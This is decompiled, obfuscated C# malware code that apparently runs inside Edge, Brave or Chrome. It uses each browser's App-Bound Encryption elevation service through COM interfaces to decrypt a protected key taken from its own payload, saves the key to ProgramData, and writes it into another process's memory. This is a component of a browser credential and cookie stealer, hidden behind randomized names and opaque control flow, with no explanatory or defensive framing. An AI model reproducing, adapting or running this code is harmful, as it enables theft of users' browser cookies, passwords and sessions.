using System;
using System.Diagnostics;
using System.Reflection;
using System.Runtime.InteropServices;
using G4TnPAuk79kIsLGFcCi;
using WP7cFmuodeuvtf8wAS8;
using WbElevation.Miium20Version;
using iJGS0KSKPRob5vBdXYQ;
using kmDVaHMryI7Iud0MWO7;

namespace nQjFffubPqdm9qTf8IW;

internal class qR8hWfuFfdm4TomNof8
{
	internal static qR8hWfuFfdm4TomNof8 pSbp1jYM67e0tlQ5Bnn;

	public static void ModuleEntry()
	{
		try
		{
			qceu7Zv2x1();
		}
		catch (Exception)
		{
		}
	}

	public static byte[] B12ucyc5yF()
	{
		byte[] result = default(byte[]);
		try
		{
			Assembly assembly = (Assembly)JrwdouYLhFAcDi4M3kl();
			MethodInfo? method = assembly.GetType().GetMethod("GetRawBytes", BindingFlags.Instance | BindingFlags.NonPublic);
			if (x5UcGpYGX15X6u1Eoly(method, null))
			{
				throw new InvalidOperationException("GetRawBytes method not found in assembly.");
			}
			byte[] array = (byte[])Pk6Yw7Yp3F41JyF9iaj(method, assembly, null);
			int num = 1;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1b545b0536674949bc041176e5c8d7eb == 0)
			{
				num = 0;
			}
			while (true)
			{
				switch (num)
				{
				default:
					result = array;
					num = 2;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8c0a9b4f47c443d2bfe60ead5eec5404 != 0)
					{
						num = 2;
					}
					continue;
				case 1:
					if (array == null || array.Length == 0)
					{
						throw new InvalidOperationException("Failed to retrieve assembly bytes.");
					}
					num = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6469278c15814696ac48335a22eea3f3 != 0)
					{
						num = 0;
					}
					continue;
				case 2:
					break;
				}
				break;
			}
		}
		catch (Exception)
		{
			int num2 = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_567162420346492c818c0ca907fb2d4b == 0)
			{
				num2 = 0;
			}
			result = num2 switch
			{
				_ => Array.Empty<byte>(), 
			};
		}
		return result;
	}

	private static void qceu7Zv2x1()
	{
		byte[] array = B12ucyc5yF();
		if (array.Length == 0)
		{
			return;
		}
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_48b49a19c588467ea8af58d6e35e3a2e == 0)
		{
			num = 0;
		}
		int num4 = default(int);
		byte[] array3 = default(byte[]);
		IntPtr intPtr = default(IntPtr);
		byte[] array2 = default(byte[]);
		byte[] array4 = default(byte[]);
		long num5 = default(long);
		string browserType = default(string);
		while (true)
		{
			switch (num)
			{
			default:
				num = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_833ce51a6cb04c33bf143f6377223088 == 0)
				{
					num = 1;
				}
				break;
			case 1:
				try
				{
					int num2 = AiiL38YUi7yaSgonwVa(array, array.Length - 4);
					int num3 = 10;
					while (true)
					{
						switch (num3)
						{
						case 7:
							return;
						case 9:
							num4 = AiiL38YUi7yaSgonwVa(array, array.Length - 4 - num2 + 8);
							array3 = new byte[num2 - 4 - 8];
							Buffer.BlockCopy(array, array.Length - 4 - num2 + 8 + 4, array3, 0, array3.Length);
							num3 = 8;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_88f932ab9ad24188be3507a0e0e22289 == 0)
							{
								num3 = 3;
							}
							continue;
						case 1:
							num3 = ((!(intPtr == IntPtr.Zero)) ? 5 : 3);
							continue;
						case 3:
							throw new InvalidOperationException($"Failed to get process handle for PID {num4}.");
						case 2:
							Buffer.BlockCopy((Array)p45aH4YYqKYSjd8kcEv(array2.Length), 0, array4, 1, 4);
							MLigZSYfYItmDuNBx2X(array2, 0, array4, 5, array2.Length);
							intPtr = vkjgJWuqxpPj7s0h33C.n07uehnBeV(num4);
							num3 = 0;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1993f40a493941008e506d6c636c328a == 0)
							{
								num3 = 1;
							}
							continue;
						case 5:
							try
							{
								if (TkOulhhndu(intPtr))
								{
									vkjgJWuqxpPj7s0h33C.VgcuPVdTlD(intPtr, (ulong)num5, array4);
									return;
								}
								while (true)
								{
									d1UNYmY36Dj7hw1loHg(intPtr, (IntPtr)num5, array4);
									int num6 = 1;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_097f6095eb29451384d9f57394f0cbbe == 0)
									{
										num6 = 1;
									}
									switch (num6)
									{
									case 1:
										return;
									}
								}
							}
							finally
							{
								vkjgJWuqxpPj7s0h33C.GaLudWfBI0(intPtr);
							}
						case 4:
							try
							{
								SaveAppBoundKey.SaveKeyToProgramData(array2, browserType);
							}
							catch (Exception)
							{
							}
							break;
						case 10:
							if (num2 <= 0 || num2 > array.Length)
							{
								throw new InvalidOperationException("Invalid payload length.");
							}
							num5 = OXlRyGYBs5whApqJREJ(array, array.Length - 4 - num2);
							num3 = 9;
							continue;
						case 6:
							browserType = (string)k0VamrYjFJtEwhKKBbC();
							num3 = 4;
							continue;
						case 8:
							array2 = A9MusRBS3O(array3);
							if (array2 == null)
							{
								array2 = new byte[0];
								num3 = 6;
								continue;
							}
							goto case 6;
						}
						array4 = new byte[5 + array2.Length];
						Buffer.BlockCopy(new byte[1] { 1 }, 0, array4, 0, 1);
						num3 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_938cb90b2e4f4c8b886168c43f551b4d == 0)
						{
							num3 = 2;
						}
					}
				}
				catch (Exception)
				{
					return;
				}
			}
		}
	}

	private static string XVMuvhi6Uh()
	{
		string result = default(string);
		try
		{
			string text = ((string)tKATyhYrBVAW7G4R1Sh(Process.GetCurrentProcess().MainModule)).ToLower();
			int num;
			if (hVa8SkY0teiVTsJv79B(text, "msedge"))
			{
				num = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d141720b702640f2ae2fd074ceaf7beb == 0)
				{
					num = 0;
				}
				goto IL_0020;
			}
			goto IL_0060;
			IL_0020:
			while (true)
			{
				switch (num)
				{
				case 3:
					break;
				case 2:
					goto end_IL_0020;
				default:
					goto IL_00d6;
				case 1:
					goto end_IL_0020;
				}
				goto IL_0060;
				IL_00d6:
				result = "edge";
				num = 2;
				continue;
				end_IL_0020:
				break;
			}
			goto end_IL_0001;
			IL_0060:
			if (hVa8SkY0teiVTsJv79B(text, "brave"))
			{
				result = "brave";
				num = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a2037e2ddb464e04b1af571f46b721d9 == 0)
				{
					num = 0;
				}
				goto IL_0020;
			}
			result = "chrome";
			end_IL_0001:;
		}
		catch (Exception)
		{
			int num2 = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_48b49a19c588467ea8af58d6e35e3a2e != 0)
			{
				num2 = 0;
			}
			result = num2 switch
			{
				_ => "chrome", 
			};
		}
		return result;
	}

	private static void uWZu9vvdFk(ref int P_0, ref Guid P_1, ref Guid P_2)
	{
		try
		{
			string fileName = Process.GetCurrentProcess().MainModule.FileName;
			int num = 5;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_58b1e0785b75430b8d08c9ece5690aa4 == 0)
			{
				num = 2;
			}
			while (true)
			{
				switch (num)
				{
				case 4:
					return;
				case 6:
					return;
				default:
					P_1 = new Guid("708860E0-F641-4611-8895-7D867DD3675B");
					P_2 = new Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8");
					num = 6;
					break;
				case 1:
					P_0 = 1;
					P_1 = new Guid("1FCBE96C-1697-43AF-9140-2897C7C69767");
					P_2 = new Guid("c9c2b807-7731-4f34-81b7-44ff7779522b");
					return;
				case 5:
					if (hVa8SkY0teiVTsJv79B(fileName, "msedge"))
					{
						num = 1;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_83c591c4e6b746a69296a1bf7af9b499 == 0)
						{
							num = 1;
						}
						break;
					}
					goto case 3;
				case 3:
					if (!hVa8SkY0teiVTsJv79B(fileName, "brave"))
					{
						P_0 = 0;
						num = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6469278c15814696ac48335a22eea3f3 != 0)
						{
							num = 0;
						}
					}
					else
					{
						P_0 = 2;
						num = 2;
					}
					break;
				case 2:
					P_1 = new Guid("576B31AF-6369-4B6B-8560-E4B203A97A8B");
					P_2 = new Guid("F396861E-0C8E-4C71-8256-2FAE6D759CE9");
					num = 2;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9e71c73daa7044aaabfed909d2785f28 == 0)
					{
						num = 4;
					}
					break;
				}
			}
		}
		catch (Exception)
		{
			P_0 = 0;
			int num2 = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3917a116a02d48d1875b5fd9d8d7bb3c != 0)
			{
				num2 = 1;
			}
			while (true)
			{
				switch (num2)
				{
				default:
					P_2 = new Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8");
					return;
				case 1:
					P_1 = new Guid("708860E0-F641-4611-8895-7D867DD3675B");
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ed08ec4c29f04d56a359cb000b34bd97 != 0)
					{
						num2 = 0;
					}
					break;
				}
			}
		}
	}

	private static byte[] A9MusRBS3O(byte[] P_0)
	{
		uint num = 4u;
		uint num2 = uint.MaxValue;
		int num3 = 4;
		Guid empty2 = default(Guid);
		Guid empty = default(Guid);
		byte[] result = default(byte[]);
		uint num4 = default(uint);
		uint num5 = default(uint);
		uint num6 = default(uint);
		uint num7 = default(uint);
		IntPtr intPtr = default(IntPtr);
		IntPtr zero2 = default(IntPtr);
		int num13 = default(int);
		while (true)
		{
			switch (num3)
			{
			case 3:
			{
				int num8 = 0;
				uWZu9vvdFk(ref num8, ref empty2, ref empty);
				IntPtr zero = IntPtr.Zero;
				try
				{
					int num9 = vkjgJWuqxpPj7s0h33C.DlGuCtlSPX(ref empty2, IntPtr.Zero, num, ref empty, out zero);
					int num10 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_898275628a3b43838501573598b6b1fd != 0)
					{
						num10 = 1;
					}
					while (true)
					{
						switch (num10)
						{
						case 2:
							result = null;
							break;
						case 5:
							num9 = vkjgJWuqxpPj7s0h33C.MNhuytxdZF(zero, num2, num4, IntPtr.Zero, num5, num6, IntPtr.Zero, num7);
							if (num9 < 0)
							{
								num10 = 0;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_567162420346492c818c0ca907fb2d4b != 0)
								{
									num10 = 0;
								}
								continue;
							}
							goto case 3;
						default:
							result = null;
							break;
						case 4:
							rlrOECYovaKk4I0aXsO(P_0, 0, intPtr, P_0.Length);
							num10 = 6;
							continue;
						case 1:
							if (num9 < 0)
							{
								num10 = 2;
								if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_cfb2a9c9b9124094b466734214b8cc10 == 0)
								{
									num10 = 0;
								}
								continue;
							}
							goto case 5;
						case 3:
							intPtr = vkjgJWuqxpPj7s0h33C.fRCuxlArka(P_0, (uint)P_0.Length);
							if (intPtr == IntPtr.Zero)
							{
								result = null;
								break;
							}
							num10 = 1;
							if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_130a4f42769b4159bdfd1df4f42ff1bc == 0)
							{
								num10 = 4;
							}
							continue;
						case 6:
							zero2 = IntPtr.Zero;
							num10 = 7;
							continue;
						case 7:
							try
							{
								int num12;
								uint num11;
								switch (num8)
								{
								default:
									num12 = 8;
									goto IL_023c;
								case 0:
									num9 = ((VE55GZu0kSW16yQT2Fs.JySVcHMLmYWEid7afhX)Marshal.GetObjectForIUnknown(zero)).WHfSv13qFU(intPtr, out zero2, out num11);
									num12 = 0;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ec852cee07534237959d31147e6e610b == 0)
									{
										num12 = 0;
									}
									goto IL_023c;
								case 2:
									goto IL_02d0;
								case 1:
									{
										num9 = ((VE55GZu0kSW16yQT2Fs.PW9UBcMGVDoesCG4DrK)jncYp0YqEg4GCRFG655(zero)).WHfSv13qFU(intPtr, out zero2, out num11);
										goto IL_0315;
									}
									IL_02d0:
									num9 = ((VE55GZu0kSW16yQT2Fs.J491buMpSImfFdYpDkj)Marshal.GetObjectForIUnknown(zero)).WHfSv13qFU(intPtr, out zero2, out num11);
									num12 = 2;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_004e033a848c4772ac6e7e08b4974318 != 0)
									{
										num12 = 5;
									}
									goto IL_023c;
									IL_023c:
									while (true)
									{
										switch (num12)
										{
										case 2:
											break;
										case 4:
											goto IL_02d0;
										case 1:
										case 8:
											result = null;
											num12 = 2;
											continue;
										default:
											goto IL_0315;
										case 3:
											result = null;
											break;
										case 6:
											goto IL_0371;
										case 7:
										{
											byte[] array = new byte[num13];
											EG0eTHYkGHX7n1IR3nX(zero2, array, 0, num13);
											result = array;
											break;
										}
										}
										break;
									}
									break;
									IL_0315:
									if (num9 < 0)
									{
										num12 = 2;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_65c76282d53248ddb1c4ede658022c5d != 0)
										{
											num12 = 3;
										}
										goto IL_023c;
									}
									goto IL_0371;
									IL_0371:
									num13 = Marshal.SystemMaxDBCSCharSize * (int)vkjgJWuqxpPj7s0h33C.bdruhnhkcN(zero2);
									num12 = 7;
									goto IL_023c;
								}
							}
							finally
							{
								if (cNrmdgYP5YIo7emrnv7(zero2, IntPtr.Zero))
								{
									O4byR4YVfvCbWTiORUx(zero2);
									int num14 = 0;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9ba120a1cd824217a1d28ab782973e99 == 0)
									{
										num14 = 0;
									}
									switch (num14)
									{
									}
								}
								Marshal.FreeBSTR(intPtr);
							}
							break;
						}
						break;
					}
				}
				catch (Exception)
				{
					int num15 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_54d89d72fec241e2bcded5d11fad4741 == 0)
					{
						num15 = 0;
					}
					result = num15 switch
					{
						_ => null, 
					};
				}
				finally
				{
					if (cNrmdgYP5YIo7emrnv7(zero, IntPtr.Zero))
					{
						JhqKhDYe7jycry3buon(zero);
						int num16 = 0;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_99ce07bc493449f0b310f60ae7f79e04 != 0)
						{
							num16 = 0;
						}
						switch (num16)
						{
						case 0:
							break;
						}
					}
				}
				goto case 5;
			}
			case 5:
				return result;
			case 1:
				empty = Guid.Empty;
				num3 = 3;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_90878a188ca14028a4eb8ad5b1631513 == 0)
				{
					num3 = 0;
				}
				break;
			case 2:
				num7 = 64u;
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_cfb2a9c9b9124094b466734214b8cc10 == 0)
				{
					num3 = 0;
				}
				break;
			default:
				empty2 = Guid.Empty;
				num3 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_898275628a3b43838501573598b6b1fd == 0)
				{
					num3 = 1;
				}
				break;
			case 4:
				num4 = uint.MaxValue;
				num5 = 6u;
				num6 = 3u;
				num3 = 2;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_b35f1401443a4a88ad814dd0a9ee33c8 == 0)
				{
					num3 = 2;
				}
				break;
			}
		}
	}

	[DllImport("kernel32.dll", EntryPoint = "IsWow64Process", SetLastError = true)]
	public static extern bool pM3uabxECE(IntPtr P_0, out bool P_1);

	public static bool TkOulhhndu(IntPtr P_0)
	{
		bool result;
		try
		{
			if (!pM3uabxECE(P_0, out var flag))
			{
				int num = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bd1f64f8640b43beb7d8bb55f24da443 != 0)
				{
					num = 1;
				}
				switch (num)
				{
				case 1:
					result = Environment.Is64BitOperatingSystem;
					goto end_IL_0001;
				}
			}
			result = !flag;
			end_IL_0001:;
		}
		catch (Exception)
		{
			result = Dn3tE0YwbM5pFRYRItH();
			int num2 = 0;
			if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a2037e2ddb464e04b1af571f46b721d9 != 0)
			{
				num2 = 0;
			}
			switch (num2)
			{
			case 0:
				break;
			}
		}
		return result;
	}

	public qR8hWfuFfdm4TomNof8()
	{
		jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
		XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
		base._002Ector();
		int num = 0;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_0ecd11186c6a42fcaf4127e3397d2103 == 0)
		{
			num = 0;
		}
		switch (num)
		{
		case 0:
			break;
		}
	}

	internal static bool gdEgVYYKh3iQdIarEQl()
	{
		return pSbp1jYM67e0tlQ5Bnn == null;
	}

	internal static qR8hWfuFfdm4TomNof8 o0i3W4YSe7vBW0llFbd()
	{
		return pSbp1jYM67e0tlQ5Bnn;
	}

	internal static object JrwdouYLhFAcDi4M3kl()
	{
		return Assembly.GetExecutingAssembly();
	}

	internal static bool x5UcGpYGX15X6u1Eoly(object P_0, object P_1)
	{
		return (MethodInfo?)P_0 == (MethodInfo?)P_1;
	}

	internal static object Pk6Yw7Yp3F41JyF9iaj(object P_0, object P_1, object P_2)
	{
		return ((MethodBase)P_0).Invoke(P_1, (object?[]?)P_2);
	}

	internal static int AiiL38YUi7yaSgonwVa(object P_0, int P_1)
	{
		return BitConverter.ToInt32((byte[])P_0, P_1);
	}

	internal static long OXlRyGYBs5whApqJREJ(object P_0, int P_1)
	{
		return BitConverter.ToInt64((byte[])P_0, P_1);
	}

	internal static object k0VamrYjFJtEwhKKBbC()
	{
		return XVMuvhi6Uh();
	}

	internal static object p45aH4YYqKYSjd8kcEv(int P_0)
	{
		return BitConverter.GetBytes(P_0);
	}

	internal static void MLigZSYfYItmDuNBx2X(object P_0, int P_1, object P_2, int P_3, int P_4)
	{
		Buffer.BlockCopy((Array)P_0, P_1, (Array)P_2, P_3, P_4);
	}

	internal static bool d1UNYmY36Dj7hw1loHg(IntPtr P_0, IntPtr P_1, object P_2)
	{
		return vkjgJWuqxpPj7s0h33C.gj3uVlS2tV(P_0, P_1, (byte[])P_2);
	}

	internal static object tKATyhYrBVAW7G4R1Sh(object P_0)
	{
		return ((ProcessModule)P_0).FileName;
	}

	internal static bool hVa8SkY0teiVTsJv79B(object P_0, object P_1)
	{
		return ((string)P_0).Contains((string)P_1);
	}

	internal static void rlrOECYovaKk4I0aXsO(object P_0, int P_1, IntPtr P_2, int P_3)
	{
		Marshal.Copy((byte[])P_0, P_1, P_2, P_3);
	}

	internal static object jncYp0YqEg4GCRFG655(IntPtr P_0)
	{
		return Marshal.GetObjectForIUnknown(P_0);
	}

	internal static void EG0eTHYkGHX7n1IR3nX(IntPtr P_0, object P_1, int P_2, int P_3)
	{
		Marshal.Copy(P_0, (byte[])P_1, P_2, P_3);
	}

	internal static bool cNrmdgYP5YIo7emrnv7(IntPtr P_0, IntPtr P_1)
	{
		return P_0 != P_1;
	}

	internal static void O4byR4YVfvCbWTiORUx(IntPtr P_0)
	{
		Marshal.FreeBSTR(P_0);
	}

	internal static int JhqKhDYe7jycry3buon(IntPtr P_0)
	{
		return Marshal.Release(P_0);
	}

	internal static bool Dn3tE0YwbM5pFRYRItH()
	{
		return Environment.Is64BitOperatingSystem;
	}
}
